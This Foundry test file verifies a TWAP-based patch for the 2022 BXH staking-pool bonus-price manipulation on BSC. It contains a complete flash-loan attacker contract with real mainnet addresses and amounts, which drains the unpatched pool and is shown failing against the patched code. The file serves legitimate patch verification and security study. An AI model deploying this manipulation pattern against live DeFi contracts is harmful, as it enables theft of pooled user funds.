// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the BXH TokenStakingPoolDelegate bonus-price manipulation (Sep 2022).
//
// The fix (patch/fix.diff): getITokenBonusAmount() values the pending BXH reward at a per-pool
// time-weighted average price that updatePool() builds from the BXH/USDT pair's cumulative price
// (Uniswap V2 TWAP, window >= 1 hour), instead of at the pair's live getReserves(). The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-09-BXH_exp --match-path test/BXH_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

interface IRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IStakingLike {
    function deposit(uint256 _pid, uint256 _amount) external;
    function updatePool(uint256 _pid) external;
    function pending(uint256 _pid, address _user) external view returns (uint256, uint256);
    function getITokenBonusAmount(uint256 _pid, uint256 _amountInToken) external view returns (uint256);
    function userInfo(uint256, address)
        external
        view
        returns (uint256 amount, uint256 rewardDebt, uint256 rewardReceived, uint256 lastReceived);
}

address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
address constant BXH = 0x6D1B7b59e3fab85B7d3a3d86e505Dd8e349EA7F3;
address constant USDT_WBNB_PAIR = 0x16b9a82891338f9bA80E2D6970FddA79D1eb0daE;
address constant BXH_USDT_PAIR = 0x919964B7f12A742E3D33176D7aF9094EA4152e6f; // token0 = USDT, token1 = BXH
address constant BXH_ROUTER = 0x6A1A6B78A57965E8EF8D1C51d92701601FA74F01;
address constant STAKING = 0x27539B1DEe647b38e1B987c41C5336b1A8DcE663;
address constant STAKER = 0x4e77DF7b9cDcECeC4115e59546F3EAcBA095a89f; // pre-existing staker = attack contract

/// The attack of test/BXH_exp.sol as a standalone contract (the same code the Playground etches at
/// the staker address 0x4e77..., where deposit(0,0) harvests that staker's reward).
contract BXHAttacker {
    uint256 constant FLASH_BORROW = 3_178_800_000_000_000_000_000_000; // 3,178,800 USDT
    uint256 constant POOL_GIFT = 805_614_870_582_412_124_618; // 805.6 USDT top-up so the payout fits

    function run() external {
        IPairLike(USDT_WBNB_PAIR).swap(FLASH_BORROW, 0, address(this), "0x");
    }

    function pancakeCall(address, uint256 amount0, uint256, bytes calldata) external {
        require(msg.sender == USDT_WBNB_PAIR, "only flash pair");
        IERC20Like(USDT).approve(BXH_ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = USDT;
        path[1] = BXH;
        IRouterLike(BXH_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            IERC20Like(USDT).balanceOf(address(this)) - POOL_GIFT, 1, path, address(this), block.timestamp
        );
        IERC20Like(USDT).transfer(STAKING, POOL_GIFT);
        IStakingLike(STAKING).deposit(0, 0);
        IERC20Like(BXH).approve(BXH_ROUTER, type(uint256).max);
        address[] memory back = new address[](2);
        back[0] = BXH;
        back[1] = USDT;
        IRouterLike(BXH_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            IERC20Like(BXH).balanceOf(address(this)), 1, back, address(this), block.timestamp
        );
        IERC20Like(USDT).transfer(USDT_WBNB_PAIR, amount0 + amount0 * 26 / 10_000);
    }
}

contract BXHPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x27539b1dee647b38e1b987c41c5336b1a8dce663.hex";
    IERC20Like constant usdt = IERC20Like(USDT);
    IStakingLike constant staking = IStakingLike(STAKING);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 21_727_289);
        vm.label(STAKING, "TokenStakingPoolDelegate");
        vm.label(STAKER, "staker/attacker");
        vm.label(BXH_USDT_PAIR, "BXH/USDT pair");
    }

    function _applyPatch() internal {
        vm.etch(STAKING, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Put the attack code at the staker address, as the historical attack contract was.
    function _armAttacker() internal {
        vm.etch(STAKER, address(new BXHAttacker()).code);
    }

    /// Start a TWAP window (anyone may call the public updatePool) and let one hour pass.
    function _warmUpTwap() internal {
        staking.updatePool(0);
        vm.warp(block.timestamp + 1 hours);
        vm.roll(block.number + 1200);
    }

    /// Control: the unpatched pool pays ~40,821 USDT for a ~15 BXH reward.
    function test_vulnerable_bonusReserveDrained() public {
        _armAttacker();
        uint256 poolBefore = usdt.balanceOf(STAKING);
        uint256 attackerBefore = usdt.balanceOf(STAKER);
        BXHAttacker(STAKER).run();
        uint256 profit = usdt.balanceOf(STAKER) - attackerBefore;
        emit log_named_decimal_uint("vulnerable: pool USDT before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool USDT after", usdt.balanceOf(STAKING), 18);
        emit log_named_decimal_uint("vulnerable: attacker profit (USDT)", profit, 18);
        assertGt(profit, 31_000e18, "vulnerable pool should be drained");
        assertLt(usdt.balanceOf(STAKING), 100e18, "bonus reserve emptied");
    }

    /// The same attack, same block, against the patched code: the harvest has no TWAP to price
    /// the bonus with (just upgraded), so it reverts and the whole flash-loan transaction unwinds.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        _armAttacker();
        uint256 poolBefore = usdt.balanceOf(STAKING);
        uint256 attackerBefore = usdt.balanceOf(STAKER);
        (, uint256 debtBefore,,) = staking.userInfo(0, STAKER);

        vm.expectRevert(bytes("bonus price not ready"));
        BXHAttacker(STAKER).run();

        (, uint256 debtAfter,,) = staking.userInfo(0, STAKER);
        emit log_named_decimal_uint("patched: pool USDT before", poolBefore, 18);
        emit log_named_decimal_uint("patched: pool USDT after", usdt.balanceOf(STAKING), 18);
        assertEq(usdt.balanceOf(STAKING), poolBefore, "bonus reserve untouched");
        assertEq(usdt.balanceOf(STAKER), attackerBefore, "attacker gains nothing");
        assertEq(debtAfter, debtBefore, "staker's reward not consumed");
    }

    /// With a live TWAP the skew does not move the price: the attack cannot even repay its loan.
    function test_patched_exploitBlockedWithTwap() public {
        _applyPatch();
        _warmUpTwap();
        _armAttacker();
        uint256 poolBefore = usdt.balanceOf(STAKING);
        uint256 attackerBefore = usdt.balanceOf(STAKER);

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        BXHAttacker(STAKER).run();

        emit log_named_decimal_uint("patched+TWAP: pool USDT before", poolBefore, 18);
        emit log_named_decimal_uint("patched+TWAP: pool USDT after", usdt.balanceOf(STAKING), 18);
        assertEq(usdt.balanceOf(STAKING), poolBefore, "bonus reserve untouched");
        assertEq(usdt.balanceOf(STAKER), attackerBefore, "attacker gains nothing");
    }

    /// The core of the fix, step by step: skew the pair exactly as the attacker does, then harvest.
    /// The payout follows the TWAP (~0.168 USDT/BXH), not the skewed spot (~2,713 USDT/BXH).
    function test_patched_skewDoesNotMovePayout() public {
        _applyPatch();
        _warmUpTwap();
        (uint256 pendingBxh,) = staking.pending(0, STAKER);
        (uint112 r0, uint112 r1,) = IPairLike(BXH_USDT_PAIR).getReserves();
        uint256 honestValue = pendingBxh * r0 / r1; // USDT per BXH at the honest reserves

        // the attacker's skew: 3,177,994.39 USDT -> BXH on the same pair
        deal(USDT, address(this), 3_177_994_385_129_417_587_875_382);
        usdt.approve(BXH_ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = USDT;
        path[1] = BXH;
        IRouterLike(BXH_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            usdt.balanceOf(address(this)), 1, path, address(this), block.timestamp
        );
        (r0, r1,) = IPairLike(BXH_USDT_PAIR).getReserves();
        emit log_named_decimal_uint("skewed pair USDT reserve", r0, 18);
        emit log_named_decimal_uint("skewed pair BXH reserve", r1, 18);

        uint256 stakerBefore = usdt.balanceOf(STAKER);
        vm.prank(STAKER);
        staking.deposit(0, 0);
        uint256 paid = usdt.balanceOf(STAKER) - stakerBefore;
        emit log_named_decimal_uint("pending reward (BXH)", pendingBxh, 18);
        emit log_named_decimal_uint("value at honest reserves (USDT)", honestValue, 18);
        emit log_named_decimal_uint("patched payout after skew (USDT)", paid, 18);
        assertApproxEqRel(paid, honestValue, 0.01e18, "payout at the TWAP, within 1% of the honest price");
        assertLt(paid, 10e18, "nowhere near the ~40,821 USDT of the vulnerable run");
    }

    /// Functionality: an honest harvest still pays the bonus in USDT at the market price.
    function test_patched_honestHarvestPaysBonus() public {
        _applyPatch();
        _warmUpTwap();
        staking.updatePool(0); // closes the first one-hour window: the TWAP is now set
        (uint256 pendingBxh,) = staking.pending(0, STAKER);
        (uint112 r0, uint112 r1,) = IPairLike(BXH_USDT_PAIR).getReserves();
        uint256 quoted = staking.getITokenBonusAmount(0, pendingBxh);
        uint256 poolBefore = usdt.balanceOf(STAKING);
        uint256 stakerBefore = usdt.balanceOf(STAKER);

        vm.prank(STAKER);
        staking.deposit(0, 0);

        uint256 paid = usdt.balanceOf(STAKER) - stakerBefore;
        (, uint256 debt,, uint256 lastReceived) = staking.userInfo(0, STAKER);
        (uint256 pendingAfter,) = staking.pending(0, STAKER);
        emit log_named_decimal_uint("honest pending (BXH)", pendingBxh, 18);
        emit log_named_decimal_uint("honest payout (USDT)", paid, 18);
        assertGt(paid, 0, "bonus paid");
        assertEq(paid, quoted, "payout equals the TWAP quote");
        assertApproxEqRel(paid, pendingBxh * r0 / r1, 0.01e18, "TWAP equals the unmanipulated spot price");
        assertEq(poolBefore - usdt.balanceOf(STAKING), paid, "paid from the bonus reserve");
        assertEq(pendingAfter, 0, "reward consumed");
        assertEq(lastReceived, block.timestamp);
        assertGt(debt, 0);
    }
}
